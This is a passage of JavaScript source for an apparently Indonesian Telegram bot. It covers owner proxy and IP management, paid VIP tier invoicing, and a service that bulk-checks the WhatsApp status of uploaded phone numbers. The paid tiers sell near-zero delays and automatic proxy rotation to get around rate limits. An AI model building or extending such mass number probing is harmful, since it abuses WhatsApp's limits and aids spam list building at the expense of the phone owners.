        await dbWriteQueue;
        await bot.stop('MANUAL_RESTART');
        console.log('[RESTART] Restart manual oleh owner.');
        process.exit(0);
    } catch (err) {
        console.error('[RESTART ERROR]', err);
        process.exit(1);
    }
});

bot.action('owner_back', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>⚙️ ${tb('PANEL OWNER')}</b>\n\n<blockquote>${tb('Silakan pilih menu manajemen di bawah ini:')}</blockquote>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([
            [Markup.button.callback(`🌐 ${tb('Manajemen Proxy')}`, "owner_menu_proxy")],
            [Markup.button.callback(`📢 ${tb('Manajemen Grup')}`, "owner_menu_group")],
            [Markup.button.callback('💎 Manajemen Tier & User', 'owner_tier_menu')],
            [Markup.button.callback('🌐 IP MONITOR', 'owner_ip_monitor')],
            [Markup.button.callback('📥 IMPORT IP', 'owner_import_ip')],
            [Markup.button.callback(`🔄 ${tb('Restart Bot')}`, "owner_restart_confirm")],
                [Markup.button.callback(`📢 ${tb('Broadcast Pesan')}`, "owner_broadcast")],
            [Markup.button.callback(`📌 ${tb('Pin Pesan (BCP)')}`, "owner_bcp")]
        ])
    });
});


bot.action('owner_ip_monitor', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    await safeAnswer(ctx);
    const data = ipMonitor.getIPStatus();
    const latest = data.history[0];
    const waktu = data.lastCheckedAt ? new Date(data.lastCheckedAt).toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' }) : 'Belum ada';
    const pesan = [
        '<b>🌐 IP MONITOR VPS</b>',
        '',
        `IP publik saat ini: <code>${data.currentIP || 'Belum terdeteksi'}</code>`,
        `Status pemeriksaan terakhir: <b>${latest ? latest.status : 'BELUM ADA DATA'}</b>`,
        `Pemeriksaan terakhir: ${waktu} WIB`,
        `Jumlah riwayat: <b>${data.history.length}</b>`,
        data.lastError ? `Error terakhir: <code>${String(data.lastError).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;')}</code>` : '',
        '',
        '<i>DETECTED berarti IP berhasil dibaca dari layanan pemeriksa IP publik. Ini bukan hasil pengujian status blokir pada server tujuan.</i>'
    ].filter(Boolean).join('\n');
    return safeEdit(ctx, pesan, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([
            [Markup.button.callback('🔄 CEK IP SEKARANG', 'owner_ip_check_now')],
            [Markup.button.callback('📥 IMPORT IP', 'owner_import_ip')],
            [Markup.button.callback('🔙 Kembali ke Panel', 'owner_back')]
        ])
    });
});

bot.action('owner_ip_check_now', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    await safeAnswer(ctx, 'Memeriksa IP publik VPS...');
    const result = await ipMonitor.checkIP();
    const ip = result.ip || 'Belum tersedia';
    return safeEdit(ctx, `<b>🔄 HASIL PEMERIKSAAN IP</b>\n\nIP: <code>${ip}</code>\nStatus: <b>${result.status}</b>\nWaktu: ${new Date(result.checkedAt || Date.now()).toLocaleString('id-ID', { timeZone: 'Asia/Jakarta' })} WIB`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([
            [Markup.button.callback('🌐 Detail IP Monitor', 'owner_ip_monitor')],
            [Markup.button.callback('🔙 Kembali ke Panel', 'owner_back')]
        ])
    });
});

bot.action('owner_import_ip', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, 'Akses ditolak.', { show_alert: true });
    await safeAnswer(ctx, 'Mengimpor catatan IP publik...');
    let status = ipMonitor.getIPStatus();
    if (!status.currentIP) {
        await ipMonitor.checkIP();
        status = ipMonitor.getIPStatus();
    }
    if (!status.currentIP) {
        return safeEdit(ctx, '<b>❌ IMPORT IP GAGAL</b>\n\nIP publik belum berhasil dideteksi. Coba lagi setelah koneksi VPS pulih.', {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([[Markup.button.callback('🔄 Coba Lagi', 'owner_import_ip')], [Markup.button.callback('🔙 Kembali', 'owner_back')]])
        });
    }
    const db = getDB();
    db.config.vpsPublicIP = status.currentIP;
    db.config.vpsPublicIPImportedAt = new Date().toISOString();
    if (!saveDB(db)) {
        return safeEdit(ctx, '<b>❌ IMPORT IP GAGAL</b>\n\nTidak dapat menyimpan database.json.', {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([[Markup.button.callback('🔙 Kembali', 'owner_back')]])
        });
    }
    return safeEdit(ctx, `<b>✅ CATATAN IP BERHASIL DIIMPORT</b>\n\nIP publik VPS: <code>${status.currentIP}</code>\nDisimpan di: <code>database.json</code> → <code>config.vpsPublicIP</code>\n\n<i>Import ini menyimpan informasi IP untuk referensi/monitoring. Ini tidak mengubah routing atau IP sumber koneksi VPS.</i>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([[Markup.button.callback('🌐 IP Monitor', 'owner_ip_monitor')], [Markup.button.callback('🔙 Kembali', 'owner_back')]])
    });
});

bot.action('owner_menu_proxy', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    delete ownerState[ctx.from.id]; delete tempProxyData[ctx.from.id];
    await safeAnswer(ctx);
    const db = getDB();
    await safeEdit(ctx, `<b>🌐 ${tb('MANAJEMEN PROXY')}</b>\n\n<blockquote>${tb('Total Proxy Tersimpan')}: <b>${(db.config.proxies || []).length}</b>\n\n${tb('Pilih tindakan yang ingin dilakukan:')}</blockquote>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([
            [Markup.button.callback(`➕ ${tb('Tambah Proxy')}`, "owner_proxy_add")],
            [Markup.button.callback(`📋 ${tb('Lihat Daftar Proxy')}`, "owner_proxy_list")],
            [Markup.button.callback(`📊 ${tb('Monitoring Proxy')}`, "owner_proxy_monitor")],
            [Markup.button.callback(`🧪 ${tb('Tes Semua Proxy')}`, "owner_proxy_test_all")],
            [Markup.button.callback(`🗑️ ${tb('Hapus Semua Proxy')}`, "owner_proxy_del_all")],
            [Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_back")]
        ])
    });
});

bot.command('addproxy', async (ctx) => {
    if (!isOwner(ctx.from.id)) return ctx.reply(`❌ ${tb('Akses Ditolak.')}`);
    const uid = ctx.from.id;
    ownerState[uid] = 'PROXY_BATCH'; tempProxyData[uid] = {};
    return ctx.reply(`➕ <b>${tb('TAMBAH PROXY')}</b>\n\n<blockquote>${tb('Kirim langsung data proxy dengan format')}: <code>host:port:user:pass</code>\n\n${tb('Contoh')}: <code>gw.dataimpulse.com:823:user:pass</code>\n\n${tb('Bisa beberapa proxy sekaligus, satu baris satu proxy.')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML', ...MENU_CANCEL_ONLY });
});

bot.action('owner_proxy_add', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    const uid = ctx.from.id;
    ownerState[uid] = 'PROXY_BATCH'; tempProxyData[uid] = {};
    await safeEdit(ctx, `➕ <b>${tb('TAMBAH PROXY')}</b>\n\n<blockquote>${tb('Kirim langsung data proxy dengan format')}: <code>host:port:user:pass</code>\n\n${tb('Contoh')}: <code>gw.dataimpulse.com:823:user:pass</code>\n\n${tb('Bisa beberapa proxy sekaligus, satu baris satu proxy.')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`❌ ${tb('Batal')}`, "owner_menu_proxy")]]) });
});

bot.action('owner_proxy_list', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    const db = getDB(); const proxies = db.config.proxies || [];
    if (proxies.length === 0) return safeEdit(ctx, `<b>📋 ${tb('DAFTAR PROXY')}</b>\n\n<blockquote>${tb('Belum ada proxy yang tersimpan.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
    let text = `<b>📋 ${tb('DAFTAR PROXY')} (${proxies.length})</b>\n\n`;
    proxies.forEach((p, i) => {
        const isDefault = db.config.default_proxy_id === p.id ? ' ⭐ [DEFAULT]' : '';
        const statusIcon = p.status === 'online' ? '🟢' : p.status === 'offline' ? '🔴' : '⏳';
        text += `<blockquote><b>${i + 1}.</b> ${statusIcon} <code>${p.host}:${p.port}</code>${isDefault}\n${tb('User')}: <code>${p.user}</code></blockquote>\n`;
    });
    await safeEdit(ctx, text, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
});

bot.action('owner_proxy_monitor', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    if (monitoringProxy.length === 0) {
        return safeEdit(ctx, `<b>📊 ${tb('MONITORING PROXY')}</b>\n\n<blockquote>${tb('Belum ada aktivitas proxy yang berjalan.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔄 ${tb('Refresh')}`, "owner_proxy_monitor"), Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
    }
    let text = `<b>📊 ${tb('MONITORING PROXY')} (50 ${tb('Terakhir')})</b>\n\n`;
    monitoringProxy.slice().reverse().forEach((log) => {
        const t = new Date(log.time).toLocaleTimeString('id-ID', { hour12: false });
        text += `<blockquote><b>[${t}]</b> <code>${log.host}:${log.port}</code>\n⏱️ <b>${log.ms} ms</b></blockquote>\n`;
    });
    await safeEdit(ctx, text, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔄 ${tb('Refresh')}`, "owner_proxy_monitor"), Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
});

bot.action('owner_proxy_test_all', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx, `⏳ ${tb('Menguji koneksi semua proxy...')}`);
    const db = getDB(); const proxies = db.config.proxies || [];
    if (proxies.length === 0) return safeEdit(ctx, `<b>🧪 ${tb('TES PROXY')}</b>\n\n<blockquote>${tb('Belum ada proxy yang tersimpan.')}</blockquote>`, { parse_mode: 'HTML' });
    const hasilTest = [];
    let jumlahOnline = 0;
    for (const p of proxies) {
        const mulaiTes = Date.now();
        try {
            const proxyUrl = `http://${p.user}:${p.pass}@${p.host}:${p.port}`;
            const res = await requestViaProxy('https://api.ipify.org', {}, proxyUrl, 10000);
            const msTes = Date.now() - mulaiTes;
            if (res.status === 200) { p.status = 'online'; jumlahOnline++; hasilTest.push(`✅ <code>${p.host}:${p.port}</code> → <b>Online</b> (${msTes}ms)`); }
            else { p.status = 'offline'; hasilTest.push(`❌ <code>${p.host}:${p.port}</code> → <b>Offline (HTTP ${res.status})</b>`); }
        } catch (e) { p.status = 'offline'; hasilTest.push(`❌ <code>${p.host}:${p.port}</code> → <b>Offline (${limitinReasonTeks(e && e.message || e)})</b>`); }
    }
    saveDB(db);
    await safeEdit(ctx, `<b>🧪 ${tb('HASIL TES SEMUA PROXY')}</b>\n\n<blockquote>${tb('Sehat')}: <b>${jumlahOnline}/${proxies.length}</b>\n\n${hasilTest.join('\n')}\n\n${tb('Proxy offline otomatis dikecualikan dari rotasi deteksi.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
});

bot.action('owner_proxy_del_all', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    const db = getDB(); db.config.proxies = []; db.config.default_proxy_id = null; saveDB(db);
    await safeAnswer(ctx, `✅ ${tb('Semua proxy berhasil dihapus.')}`);
    await safeEdit(ctx, `<b>✅ ${tb('SEMUA PROXY DIHAPUS')}</b>\n\n<blockquote>${tb('Daftar proxy sekarang kosong.')}</blockquote>`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_proxy")]]) });
});

bot.action('owner_menu_group', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    delete ownerState[ctx.from.id];
    await safeAnswer(ctx);
    const db = getDB();
    await safeEdit(ctx, `<b>📢 ${tb('MANAJEMEN GRUP')}</b>\n\n<blockquote>${tb('Grup Notifikasi')}: <b>${(db.config.notification_group_ids || []).length}</b>\n${tb('Grup Verifikasi')}: <b>${(db.config.verification_group_ids || []).length}/2</b>\n\n${tb('Pilih tindakan yang ingin dilakukan:')}</blockquote>`, {
        parse_mode: 'HTML',
        ...Markup.inlineKeyboard([[Markup.button.callback(`ℹ️ ${tb('Info Perintah')}`, "owner_group_info")], [Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_back")]])
    });
});

bot.action('owner_group_info', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    await safeEdit(ctx, `<b>ℹ️ ${tb('PERINTAH MANAJEMEN GRUP')}</b>\n\n<blockquote>${tb('Untuk mengatur grup, ketik perintah berikut:')}\n\n<code>/cekid</code> (${tb('Verifikasi & notifikasi')})\n<code>/addnotifall</code> (${tb('Pusat notifikasi')})\n<code>/resetverify 1</code> (${tb('Hapus verifikasi slot 1')})\n<code>/resetverify 2</code> (${tb('Hapus verifikasi slot 2')})\n<code>/resetallverify</code> (${tb('Hapus semua verifikasi')})</blockquote>`, {
        parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali')}`, "owner_menu_group")]])
    });
});

bot.action('owner_broadcast', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    ownerState[ctx.from.id] = 'AWAITING_BROADCAST';
    await safeEdit(ctx, `<b>📢 ${tb('BROADCAST PESAN')}</b>\n\n<blockquote>${tb('Silakan kirim pesan yang ingin dikirim ke SEMUA USER bot.')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML' });
    await ctx.reply("⬇️ Kirim pesan broadcast sekarang ⬇️", { ...MENU_CANCEL_ONLY });
});

bot.action('owner_bcp', async (ctx) => {
    if (!isOwner(ctx.from.id)) return safeAnswer(ctx, `❌ ${tb('Akses Ditolak.')}`, { show_alert: true });
    await safeAnswer(ctx);
    ownerState[ctx.from.id] = 'AWAITING_BCP';
    await safeEdit(ctx, `<b>📌 ${tb('PIN PESAN (BCP)')}</b>\n\n<blockquote>${tb('Silakan kirim pesan yang ingin dikirim ke SEMUA USER bot. Pesan ini juga akan otomatis di-PIN.')}\n\n${tb('Ketik batal untuk membatalkan.')}</blockquote>`, { parse_mode: 'HTML' });
    await ctx.reply("⬇️ Kirim pesan BCP sekarang ⬇️", { ...MENU_CANCEL_ONLY });
});

bot.action('check_verify', async (ctx) => {
    const isJoined = await checkMembership(ctx.from.id);
    if (isJoined) {
        await safeAnswer(ctx, `✅ ${tb('Verifikasi berhasil!')}`);
        await ctx.deleteMessage().catch(() => {});
        await kirimMenuStart(ctx);
    } else await safeAnswer(ctx, `❌ ${tb('Anda belum bergabung!')}`, { show_alert: true });
});

bot.action('close_inline', async (ctx) => {
    await safeAnswer(ctx, `${tb('Menu ditutup.')}`);
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});
});

bot.action('back_to_menu', async (ctx) => {
    await safeAnswer(ctx);
    await kirimMenuStart(ctx);
});

bot.action('paket_vip', async (ctx) => {
    await safeAnswer(ctx);
    const text = `<b>💎 ${tb('VVIP PAKET')}</b>
<b><blockquote>────────────────────

<b>${tb('KEUNTUNGAN VVIP')}:</b>
✓ ${tb('Unlimited Nomor (Tanpa Batas)')}
✓ ${tb('Jeda deteksi 0.1s')}
✓ ${tb('Cooldown antar batch 0s')}
✓ ${tb('Rotasi Proxy Otomatis')}

<b>${tb('PILIH PAKET')}:</b>

├ VVIP 1 ${tb('Hari')} — Rp5.000
├ VVIP 3 ${tb('Hari')} — Rp10.000
├ VVIP 7 ${tb('Hari')} — Rp20.000
├ VVIP 15 ${tb('Hari')} — Rp35.000
└ VVIP 30 ${tb('Hari')} — Rp50.000

${tb('Klik tombol di bawah untuk melanjutkan.')}</blockquote></b>`;
    await safeEdit(ctx, text, { parse_mode: 'HTML', ...Markup.inlineKeyboard([
        [Markup.button.callback("1 Hari - Rp5.000", "trx_VIP_1_5000")],
        [Markup.button.callback("3 Hari - Rp10.000", "trx_VIP_3_10000")],
        [Markup.button.callback("7 Hari - Rp20.000", "trx_VIP_7_20000")],
        [Markup.button.callback("15 Hari - Rp35.000", "trx_VIP_15_35000")],
        [Markup.button.callback("30 Hari - Rp50.000", "trx_VIP_30_50000")],
        [Markup.button.callback(`🏠 ${tb('HOME')}`, "back_to_menu")]
    ]) });
});

bot.action('paket_vvip', async (ctx) => {
    await safeAnswer(ctx);
    const text = `<b>👑 ${tb('XVIP PAKET')}</b>
<b><blockquote>────────────────────

<b>${tb('KEUNTUNGAN XVIP')}:</b>
✓ ${tb('Unlimited Nomor (Tanpa Batas)')}
✓ ${tb('Jeda super cepat 0.1s')}
✓ ${tb('Cooldown 0s (tanpa cooldown)')}
✓ ${tb('Prioritas Utama & Akses Penuh')}

<b>${tb('PILIH PAKET')}:</b>

├ XVIP 1 ${tb('Hari')} — Rp8.000
├ XVIP 3 ${tb('Hari')} — Rp15.000
├ XVIP 7 ${tb('Hari')} — Rp30.000
└ XVIP 30 ${tb('Hari')} — Rp80.000

${tb('Klik tombol di bawah untuk melanjutkan.')}</blockquote></b>`;
    await safeEdit(ctx, text, { parse_mode: 'HTML', ...Markup.inlineKeyboard([
        [Markup.button.callback("1 Hari - Rp8.000", "trx_VVIP_1_8000")],
        [Markup.button.callback("3 Hari - Rp15.000", "trx_VVIP_3_15000")],
        [Markup.button.callback("7 Hari - Rp30.000", "trx_VVIP_7_30000")],
        [Markup.button.callback("30 Hari - Rp80.000", "trx_VVIP_30_80000")],
        [Markup.button.callback(`💎 ${tb('VVIP')}`, "paket_vip"), Markup.button.callback(`🏠 ${tb('HOME')}`, "back_to_menu")]
    ]) });
});

bot.action(/^trx_(\w+)_(\d+)_(\d+)$/, async (ctx) => {
    try {
        await safeAnswer(ctx);
        const tier = (ctx.match[1] || '').toUpperCase();
        const days = parseInt(ctx.match[2], 10);
        const price = parseInt(ctx.match[3], 10);
        const liveDb = getDB();
        if (!liveDb.config.upgradeEnabled && !isOwner(ctx.from.id)) return await safeEdit(ctx, '🔒 <b>UPGRADE TIER SEDANG DITUTUP ADMIN</b>\n\nSilakan coba lagi nanti.', { parse_mode: 'HTML' });
        const liveTier = liveDb.config.tiers && liveDb.config.tiers[tier];
        if (!liveTier || Number(liveTier.prices && liveTier.prices[days]) !== price) return await safeEdit(ctx, '❌ <b>PAKET TIDAK VALID</b>\n\nSilakan buka menu upgrade dan pilih paket yang tersedia.', { parse_mode: 'HTML' });

        if (!tier || isNaN(days) || isNaN(price) || price <= 0) {
            return await safeEdit(ctx, `❌ <b>GAGAL MEMBUAT INVOICE</b>\n\n<blockquote>Data paket tidak valid. Silakan pilih ulang dari menu VIP.</blockquote>`, { parse_mode: 'HTML' });
        }

        const trxId = `TRX${Date.now()}${Math.floor(Math.random() * 100)}`;
        const pending = getPending();
        pending[trxId] = { userId: ctx.from.id, name: ctx.from.first_name, tier, days, price, status: 'WAITING_QR' };
        savePending(pending);
        await kirimNotifGrup(`🧾 <b>INVOICE BARU</b>\n\n<blockquote>Invoice: <code>${trxId}</code>\nUser: ${esc(ctx.from.first_name || 'User')}\nUser ID: <code>${ctx.from.id}</code>\nPaket: <b>${tier} ${days} hari</b>\nHarga: <b>Rp${price.toLocaleString('id-ID')}</b>\nStatus: Menunggu QRIS</blockquote>`);

        const methodsText = (getDB().config.payment_methods || []).map(m => `\n• <b>${esc(m.name)}</b>: ${esc(m.detail)}`).join('') || '\nBelum ada metode pembayaran yang dikonfigurasi. Admin akan mengirim instruksi pembayaran.';
        await safeEdit(ctx, `🧾 <b>INVOICE ${trxId}</b>\n\n<blockquote>Paket: ${tier} ${days} Hari\nHarga: <b>Rp${price.toLocaleString('id-ID')}</b>\n\n<b>Metode pembayaran:</b>${methodsText}</blockquote>\n\nKirim bukti pembayaran melalui tombol di bawah setelah transfer.`, {
            parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback("📤 Kirim Bukti Bayar", `bukti_${trxId}`)]])
        });

        for (const method of (getDB().config.payment_methods || [])) {
            if (method.fileId) {
                await bot.telegram.sendPhoto(ctx.from.id, method.fileId, { caption: `💳 ${esc(method.name)}\n${esc(method.detail)}`, parse_mode: 'HTML' }).catch(() => {});
            }
        }

        for (const adminId of OWNER_IDS) {
            const ownerMessage = await bot.telegram.sendMessage(adminId, `<b>🚨 PESANAN BARU MASUK 🚨</b>\n\n<blockquote>ID: <code>${trxId}</code>\n👤 Nama: ${ctx.from.first_name}\n🆔 ID User: <code>${ctx.from.id}</code>\n📦 Paket: ${tier} (${days} Hari)\n💵 Harga: <b>Rp${price.toLocaleString('id-ID')}</b></blockquote>\n\n<i>Silakan balas (reply) pesan ini dengan FOTO QRIS untuk dikirim ke user.</i>`, {
                parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.url("🤖 Buka Bot", `https://t.me/${BOT_USERNAME}`)]])
            }).catch(() => null);

            if (ownerMessage) pendingOwnerReplyMap[ownerMessage.message_id] = { trxId, userId: ctx.from.id };
        }
    } catch (err) {}
});

bot.action(/^bukti_(.+)$/, async (ctx) => {
    await safeAnswer(ctx, "Silakan kirim foto bukti pembayaran Anda.");
    const trxId = ctx.match[1];
    const pending = getPending();
    const trx = pending[trxId];
    if (!trx) return ctx.reply("❌ Invoice tidak ditemukan atau sudah diproses.");
    if (String(trx.userId) !== String(ctx.from.id)) return ctx.reply("❌ Invoice ini bukan milik Anda.");
    await ctx.reply(`📤 Silakan kirim <b>foto bukti pembayaran</b> untuk invoice <code>${trxId}</code>.\n\nBot akan meneruskan bukti ke Admin.`, { parse_mode: 'HTML' });
});

bot.action('copy_siap', async (ctx) => {
    const numbers = lastSiapUser[ctx.from.id];
    if (numbers && numbers.length > 0) {
        await safeAnswer(ctx, `${tb('Berhasil disalin!')}`);
        await ctx.reply(`\`${numbers.map(n => `+${n.replace(/\+/g, '')}`).join('\n')}\``, { parse_mode: 'Markdown' });
    } else {
        await safeAnswer(ctx, `❌ ${tb('Tidak ada data.')}`, { show_alert: true });
    }
});

bot.action('export_detek', async (ctx) => {
    const hasilRaw = lastHasilDetekUser[ctx.from.id];
    if (!hasilRaw || hasilRaw.length === 0) {
        return safeAnswer(ctx, `❌ ${tb('Tidak ada data untuk diexport.')}`, { show_alert: true });
    }

    const snapshot = hasilRaw.map(h => ({
        nomor: String(h.nomor || '').replace(/[^\d]/g, ''),
        kategori: String(h.kategori || 'error').toUpperCase(),
        cooldown: Number(h.cooldown) || 0
    }));

    await safeAnswer(ctx, `✅ ${tb('Berhasil diexport!')}`);
    await ctx.editMessageReplyMarkup({ inline_keyboard: [] }).catch(() => {});

    let txt = `HASIL DETEKSI WHATSAPP\n`;
    txt += `Tanggal: ${new Date().toLocaleString('id-ID')}\n`;
    txt += `Total: ${snapshot.length} nomor\n`;
    txt += `=======================================\n\n`;

    const groups = {};
    snapshot.forEach(h => {
        if (!groups[h.kategori]) groups[h.kategori] = [];
        groups[h.kategori].push(h);
    });

    for (const kat of Object.keys(groups)) {
        txt += `[${kat}] - ${groups[kat].length} nomor\n`;
        groups[kat].forEach(h => {
            txt += `  +${h.nomor}`;
            if (h.cooldown > 0) txt += ` (Cooldown: ${detikKeTeks(h.cooldown)})`;
            txt += `\n`;
        });
        txt += `\n`;
    }

    const batasTeks = 3800;
    const chunks = [];
    for (let i = 0; i < txt.length; i += batasTeks) {
        chunks.push(txt.slice(i, i + batasTeks));
    }

    for (let i = 0; i < chunks.length; i++) {
        const aman = chunks[i].replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
        const judul = chunks.length > 1 ? `<b>EXPORT BAGIAN ${i + 1}/${chunks.length}</b>\n` : `<b>📁 HASIL DETEKSI</b>\n`;
        await ctx.reply(`${judul}<pre>${aman}</pre>`, { parse_mode: 'HTML' }).catch(() => {});
        if (i < chunks.length - 1) await jeda(500);
    }
});

bot.action('mulai_deteksi', async (ctx) => {
    const userId = String(ctx.from.id);
    const db = bacaProses();
    const antrean = db[userId];

    if (!antrean || !antrean.numbers?.length) {
        return ctx.answerCbQuery(
            'Antrean tidak ditemukan.',
            { show_alert: true }
        );
    }

    if (antrean.status === 'running') {
        return ctx.answerCbQuery(
            'Proses sedang berjalan.',
            { show_alert: true }
        );
    }

    await ctx.answerCbQuery();
    await ctx.deleteMessage().catch(() => {});

    const total = antrean.numbers.length;

    await ctx.reply(
        `📊 <b>PILIH JUMLAH NOMOR</b>\n\n` +
        `📞 Nomor tersedia: <b>${total}</b>\n\n` +
        `Pilih jumlah nomor yang ingin diproses:`,
        {
            parse_mode: 'HTML',
            ...Markup.inlineKeyboard([
                [
                    Markup.button.callback('50', 'jumlah_detek_50'),
                    Markup.button.callback('100', 'jumlah_detek_100'),
                    Markup.button.callback('200', 'jumlah_detek_200')
                ],
                [
                    Markup.button.callback('300', 'jumlah_detek_300'),
                    Markup.button.callback('400', 'jumlah_detek_400')
                ],
                [
                    Markup.button.callback('✏️ CUSTOM', 'jumlah_detek_custom')
                ]
            ])
        }
    );
});

bot.action(/^jumlah_detek_(50|100|200|300|400)$/, async (ctx) => {
    const userId = String(ctx.from.id);
    const jumlah = Number(ctx.match[1]);

    await prosesPilihanJumlah(ctx, userId, jumlah);
});

bot.action('jumlah_detek_custom', async (ctx) => {
    const userId = String(ctx.from.id);

    const db = bacaProses();
    const antrean = db[userId];

    if (!antrean || !antrean.numbers?.length) {
        return ctx.answerCbQuery(
            'Antrean tidak ditemukan.',
            { show_alert: true }
        );
    }

    await ctx.answerCbQuery();
    await ctx.deleteMessage().catch(() => {});

    pendingJumlahDetek.set(userId, {
        chatId: ctx.chat.id
    });

    await ctx.reply(
        `✏️ <b>MASUKKAN JUMLAH NOMOR</b>\n\n` +
        `Nomor tersedia: <b>${antrean.numbers.length}</b>\n\n` +
        `Kirim jumlah nomor yang ingin diproses.\n\n` +
        `Contoh: <code>750</code>\n\n` +
        `Ketik <code>batal</code> untuk membatalkan.`,
        { parse_mode: 'HTML' }
    );
});

async function prosesPilihanJumlah(ctx, userId, jumlah) {
    const db = bacaProses();
    const antrean = db[userId];

    if (!antrean || !antrean.numbers?.length) {
        return ctx.answerCbQuery(
            'Antrean tidak ditemukan.',
            { show_alert: true }
        );
    }

    if (antrean.status === 'running') {
        return ctx.answerCbQuery(
            'Proses sedang berjalan.',
            { show_alert: true }
        );
    }

    const totalTersedia = antrean.numbers.length;

    if (!Number.isInteger(jumlah) || jumlah < 1) {
        return ctx.answerCbQuery(
            'Jumlah tidak valid.',
            { show_alert: true }
        );
    }

    const jumlahFinal = Math.min(jumlah, totalTersedia);
    const isProxyMode = (userId.mode || lastModeUser[ctx.from.id] || 'proxy') === 'proxy';
    const nomorTerpilih = antrean.numbers.slice(0, jumlahFinal);

    antrean.status = 'selected';
antrean.total_dipilih = jumlahFinal;
antrean.selected_at = new Date().toISOString();

db[userId] = antrean;
simpanProses(db);

if (ctx.callbackQuery) {
    await ctx.answerCbQuery('Jumlah berhasil dipilih.');
}

    await ctx.deleteMessage().catch(() => {});

    await ctx.reply(
        `✅ <b>JUMLAH BERHASIL DIPILIH</b>\n\n` +
        `📞 Nomor dipilih: <b>${jumlahFinal}</b>\n` +
        `📂 Nomor tersedia: <b>${totalTersedia}</b>\n\n` +
        `Status: <b>MENYIAPKAN PROSES</b>`,
        { parse_mode: 'HTML' }
    );

    await jalankanDetek(ctx, nomorTerpilih, isProxyMode);
}
bot.action('hapus_antrean', async (ctx) => {
    const userId = String(ctx.from.id);

    const db = bacaProses();

    if (!db[userId]) {
        return ctx.answerCbQuery(
            'Antrean tidak ditemukan.',
            { show_alert: true }
        );
    }

    if (db[userId].status === 'running') {
        return ctx.answerCbQuery(
            'Antrean sedang diproses dan tidak dapat dihapus.',
            { show_alert: true }
        );
    }

    delete db[userId];
simpanProses(db);

await ctx.answerCbQuery('Antrean berhasil dihapus.');

await ctx.deleteMessage().catch(() => {});

await ctx.reply('🗑 Antrean berhasil dihapus.');
});
bot.action('retry_ngambek', async (ctx) => {
    const stored = ambilDataDeteksiUser(ctx.from.id);
    const ngambekNumbers = stored.ngambek.slice();
    if (ngambekNumbers.length === 0) return safeAnswer(ctx, `❌ ${tb('Tidak ada nomor ngambek untuk dicek ulang.')}`, { show_alert: true });
    await safeAnswer(ctx, `🔄 ${tb('Mengecek ulang')} ${ngambekNumbers.length} ${tb('nomor ngambek...')}`);
